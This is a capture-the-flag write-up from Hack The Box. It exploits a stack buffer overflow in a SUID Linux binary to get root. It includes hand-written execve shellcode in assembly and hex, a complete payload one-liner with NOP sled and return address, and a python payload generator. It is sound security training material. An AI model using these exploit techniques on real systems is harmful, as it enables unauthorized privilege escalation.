---
platform: hack the box
category: pwn
difficulty: easy
perceived-difficulty: easy-medium
date: 2026-12-12
---
# Skill Assessment Stack-Based Buffer Overflows on Linux x86

---
## Context
We have access to a Linux machine over SSH, with a standard user `htb-student`. This user can leave a message to the administrator through a custom program called `leave_msg` and every message is stored in `/home/htb-student/msg.txt`. 

The binary is used like this :
```bash
./leave_msg "my message"
```

The `SUID` bit is set on the binary, which means we can run it with the privileges of the owner, i.e. the admin, who is **root**. So `htb-student` can execute the binary with root privileges.  

>It's good to know that our binary doesn't have any protections enabled: no Canary, no NX, no ASLR.

---
## Goal
We have to examine the program and find out if it is vulnerable to a Stack-Based Buffer Overflow and, if so, exploit it to read `/root/flag.txt` and get the flag.

We have 4 questions to answer during the walkthrough :

1. **Determine the file type of "leave_msg" binary and submit it as the answer**;
2. **How many bytes in total must be sent before reaching EIP?**
3. **Submit the size of the stack space after overwriting the EIP as the answer. (Format: 0x00000)**;
4. **Read the file "/root/flag.txt" and submit the content as the answer**.
---
## Walkthrough

**1. Determine the file type**
Using the `file` command, we find out that the binary is an `ELF 32-bit`.

**2. How many bytes in total must be sent before reaching EIP?**
What we are looking for here is the total offset before we reach the saved return address (the value that ends up in `eip`).

For the sake of learning, we determine the offset by **reading the assembly** code rather than using `pwntools` (covered in *Beyond the solution*). We aren't given the binary, so we will use `gdb` directly on the remote machine to disassemble and read the code.

Once we read the code, we see that the message is passed on the stack via `argv[]` when the program is launched. The `leavemsg` function copies this message into a local buffer using `strcpy` (which is a vulnerable function but we will come back to this later), then writes it to the file using `fputs`.

Let's first determine the size of the buffer that receives the message, from this part of the code:
```asm
leavemsg:
push   ebp
mov    ebp,esp
push   ebx
sub    esp,0x804
[...]
push   DWORD PTR [ebp+0x8]
lea    eax,[ebp-0x808]
push   eax
call   0x4e0 <strcpy@plt>
[...]
```

The prologue of the function freezes `ebp`. Then, the `push ebx` moves `esp` to `ebp - 0x04` (the stack grows downward). The `sub esp, 0x804` reserves a 2052-byte local area. So, the buffer starts at `[ebp - 0x808]`. We can confirm this with the `strcpy` call whose destination pointer is set to `[ebp-0x808]`.

We can conclude that the buffer is **2052 bytes** long. However, we ought to remember that ***the buffer size isn't the offset*** we are after. The return address is pushed by the `call` instruction, just before the prologue runs. The prologue then pushes two registers onto the stack, adding 8 bytes between the end of the buffer and the return address. The offset is therefore **2052 + 8 = 2060 bytes**.

**3. Size of the stack space after overwriting the EIP.**
To find this size, we have to overwrite the `eip` register using gdb in our case and after, check what is the size of the stack at this point. Because, the size of the stack is grown on demand by the kernel when more space is needed. 

We will then run this command in gdb : 
```bash
(gdb) run $(python -c 'print "\x55"*2060 + "\x99"*4')
```

After verifying that we are controlling `eip`, we can check the stack size using this command :
```bash
(gdb) info proc mappings
process 2100
Mapped address spaces:

	Start Addr   End Addr       Size     Offset objfile
	[SNIP]
	0xfffdc000 0xffffe000    0x22000        0x0 [stack]
```

The size of the stack, after overwriting the `eip` register is `0x22000` bytes.

**4. Read the file "/root/flag.txt"**
At this point, the vulnerability is pretty clear : it's the use of `strcpy`. This function copies a source string into a destination without any length check, it only stops at the first NULL byte, i.e. `\0`. So, if the source is longer than the destination buffer, `strcpy` will continue writing past the buffer, overflowing it and overwriting whatever follows on the stack, including the saved return address.

To exploit this, we go through the following steps :
1. Confirm we control `eip`;
2. Check that our shellcode fits in the offset;
3. Find all the bad chars;
4. Build the shellcode that avoids them;
5. Craft the final payload.

We already confirmed the **first step** : injecting `2060 * "\x55" + 4 * "\x99"` lands `0x99999999` in `eip`:
```bash
(gdb) info registers                                  
[SNIP]
ebp            0x55555555	0x55555555
[SNIP]
eip            0x99999999	0x99999999
[SNIP]
```

The **second step** is immediate : a 2060-byte offset leaves a huge space, far more than a typical `execve` shellcode.

**Third step** : To find which bytes we can't use, we inject every value from `0x01` to `0xff` into the buffer, break right after `strcpy` in gdb, and inspect the copied bytes in memory. Any byte that's missing or altered compared to what we sent is a bad char. We find four : `0x00`, `0x09`, `0x0a` and `0x20`. 

>They all come from our injection vector, not from the program: `0x00` is the null terminator `strcpy` stops on, and `0x09` (tab), `0x0a` (newline) and `0x20` (space) are word separators, since we inject through `argv`, the shell splits our argument on them before the program even sees it. 

For the **fourth step**, we decide to craft a shellcode that spawns a shell using `execve("/bin/sh", NULL, NULL)` in 32-bit assembly and free of the bad chars we found. The main pitfall is a hidden null byte. Indeed, in 32-bit we build the string on the stack in 4-byte chunks, but `"/bin/sh"` is 7 bytes, so the last chunk gets padded with a `0x00`. The classic trick is `"/bin//sh"` (8 bytes): the double slash is equivalent to a single one for Linux, and it splits cleanly into two full 4-byte chunks (`/bin`+`//sh`) with no null. 

The **last step** is to craft the payload with the following layout : `padding + nop sled + shellcode + return address`. The padding fills the space up to the return address (`offset - nop_sled - shellcode`). The nop sled is a ramp of `0x90` (NOP) bytes before the shellcode. Since the exact stack address shifts slightly between runs, we can't aim at the shellcode byte-perfectly. The return address only needs to land somewhere in the sled and execution then slides down the **NOPs** into the shellcode. We find a working return address by inspecting the stack after the `strcpy`, picking one that falls inside the sled (and contains none of our bad chars), and writing it in little-endian. 

One pitfall I ran into: the shellcode runs on the stack and pushes `/bin//sh` with `push` instructions, which move `esp` down and can overwrite the shellcode itself mid-execution. To avoid this, we add a `sub esp, X` at the very start of our shellcode, moving `esp` well below our code. We could also change the layout of the payload to put the nop sled and the shellcode after the return address. 

---
## Solution
I chose to craft a shellcode that spawns a shell with `execve`, rather than one running `cat` on the flag file.

**1. The shellcode**
We could grab a ready-made shellcode from `shellcraft` or `msfvenom`, but, again, for the sake of learning, we write ours from scratch in assembly. The call we want is:
```c
execve("/bin/sh", NULL, NULL);
```

The 32-bit assembly code is :
```asm
global _start

section .text
_start:
	sub esp, 100         ; move esp away from the shellcode so its own
					     ; push intructions won't overwrite it
	xor eax, eax         ; eax = 0
	mov al, 11           ; execve syscall number (11 on Linux x86)
	xor edx, edx         ; edx = 0 (reused as NULL below)
	
	; build "/bin//sh" on the stack (8 bytes, no null, two 4-byte chunks) 
	push edx             ; string null termination
	mov ebx, '//sh'
	push ebx
	mov ebx, '/bin'
	push ebx
	mov ebx, esp         ; ebx -> "/bin//sh" (arg1: path)

	mov ecx, edx         ; ecx = 0           (arg2: argv = NULL)
						 ; edx already 0     (arg3: envp = NULL)	
	int 0x80            ; execve("/bin//sh", NULL, NULL)
```

After compiling, we extract the shellcode from the binary with the same `pwntools` script as in [my previous write-up](./htb-shellcode-remote-exec.md), slightly extended to also check a given bad-char list:
```bash
➜ python shellcoder.py ./reverse_shell 09,0a,20
83ec6431c0b00b31d252bb2f2f736853bb2f62696e5389e389d1cd80
28 bytes - No NULL bytes
No bad chars from the provided list
```
Our shellcode is 28 bytes, with no bad chars.

**Crafting the payload**
Following the layout from the walkthrough :
```
[padding][nop_sled][shellcode][return_addr]
```

We use a **200-byte nop sled**, so the padding is `offset − nop_sled_size − shellcode_size = 2060 − 200 − 28 = 1832` bytes. 

Breaking right after the `strcpy` in gdb, we pick an address that falls inside the sled, `ffffccf8`, which becomes `f8ccffff` in little-endian for the injection. 

We now have everything; the following command builds and injects the payload:
```bash
# The remote machine uses python2
./leave_msg $(python -c 'shellcode = "83ec6431c0b00b31d252bb2f2f736853bb2f62696e5389e389d1cd80".decode("hex")
offset = 2060
nop_sled_size = 200
padding = offset - nop_sled_size - len(shellcode)
print "\x55" * padding + "\x90" * nop_sled_size + shellcode + "\xf8\xcc\xff\xff"')
```

We end up with a shell with root privileges :
```bash
# whoami
root
# 
```

---
## Result
As root, reading the flag is immediate:
```bash
# cat /root/flag.txt
HTB{wmcaJe...}
```

---
## Beyond the solution 
**Finding the offset with pwn cyclic**
Instead of reading the assembly, we can find the offset automatically with a De Bruijn pattern. We send a cyclic pattern, let the program crash, read the value that landed in `eip` and let cyclic recover the offset. Since we're 32-bit, we use `-n 4`:
```bash
pwn cyclic 2100 -n 4            # Generate a pattern
# after the crash, with the value in eip
pwn cyclic -l 0x75616170 -n  4  # -> 2060
```
This gives the same 2060. It's faster, but reading the assembly code teaches far more about the frame layout, which is why I decided to do it by hand in the walkthrough.

**Automating the payload**
Rather than the inline python2 one-liner, we can write a small python3 script that takes the shellcode, offset, nop-sled and return address as arguments and writes the raw payload to stdout :
```python
import sys

shellcode = bytes.fromhex(sys.argv[1])
offset    = int(sys.argv[2])
nop_sled  = int(sys.argv[3])
return_address = int(sys.argv[4], 16).to_bytes(4, "little")

padding = offset - nop_sled - len(shellcode)
payload = b"\x55" * padding + b"\x90" * nop_sled + shellcode + return_address

sys.stdout.buffer.write(payload)
```

The little-endian conversion of the return address is handled by the script. 
Since the script runs on our machine while the binary lives on the remote, we generate the payload into a file, copy it over, and inject it here:
```bash
./leave_msg "$(cat payload.bin)"
```

**Ready-made shellcodes** 
Instead of writing assembly, `shellcraft` or `msfvenom` give us one in seconds, e.g. `pwn shellcraft i386.linux.sh` for a shell or `i386.linux.cat /root/flag.txt` to read the flag directly. We only check it against our bad-char list. 

**Alternative payload layout**
We can place the shellcode after the return address, `padding + return address + nop_sled + shellcode`, so `esp` never descends into the shellcode. This removes the self-overwrite problem entirely (no `sub esp` needed), which is handy for a ready-made shellcode that doesn't adjust `esp` itself. The return address then points forward, into the sled that follows it. 

---
## Takeaways
This challenge really helped me picture the stack, how the frame is laid out, which way it grows and how the offset to the return address is built. I see it much more clearly now, but I still need practice before it becomes fully intuitive.

Bad chars are contextual, not a fixed list: here they come from the injection vector, not from the program itself. 

A shellcode running on the stack can overwrite itself through its own `push` instructions, something I will keep in mind and try to anticipate, with two fixes : a `sub esp` at the start, or a different layout for the payload.

Hex is a representation, not the data: I had to really internalize the difference between the hex string and the raw bytes the CPU executes, and how python2 vs python3 handle that. 